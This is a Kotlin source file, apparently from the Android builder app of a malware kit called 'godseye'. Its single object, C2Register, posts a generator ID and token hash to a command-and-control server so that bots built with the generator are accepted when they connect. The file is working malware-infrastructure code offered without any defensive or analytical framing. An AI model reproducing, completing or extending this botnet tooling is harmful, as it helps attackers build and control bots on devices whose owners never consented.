package com.godseye.generator

import org.json.JSONObject
import java.net.HttpURLConnection
import java.net.URL

/**
 * Registers the generator's gen_id + token_hash with the C2 server
 * so that bots built with this generator are accepted on connect.
 *
 * Called from BuilderActivity after a successful build.
 * Fire-and-forget on a background thread.
 */
object C2Register {

    fun register(
        c2Host:    String,
        c2Port:    Int,
        scheme:    String,
        genId:     String,
        tokenHash: String,
        onResult:  (Boolean, String) -> Unit = { _, _ -> }
    ) {
        Thread {
            val result = try {
                val httpScheme = if (scheme == "wss") "https" else "http"
                val url = URL("$httpScheme://$c2Host:$c2Port/api/generator/register")
                val conn = url.openConnection() as HttpURLConnection
                conn.requestMethod  = "POST"
                conn.doOutput       = true
                conn.connectTimeout = 10_000
                conn.readTimeout    = 10_000
                conn.setRequestProperty("Content-Type", "application/json")

                val body = JSONObject()
                    .put("gen_id",     genId)
                    .put("token_hash", tokenHash)
                    .toString()
                    .toByteArray(Charsets.UTF_8)

                conn.outputStream.use { it.write(body) }

                val code     = conn.responseCode
                val respBody = try { conn.inputStream.bufferedReader().readText() }
                               catch (_: Throwable) { conn.errorStream?.bufferedReader()?.readText() ?: "" }
                conn.disconnect()

                if (code == 200) {
                    val j = JSONObject(respBody)
                    if (j.optBoolean("ok")) Pair(true, "registered")
                    else Pair(false, j.optString("error", "unknown"))
                } else {
                    Pair(false, "HTTP $code")
                }
            } catch (t: Throwable) {
                Pair(false, t.message ?: "fail")
            }
            onResult(result.first, result.second)
        }.start()
    }
}
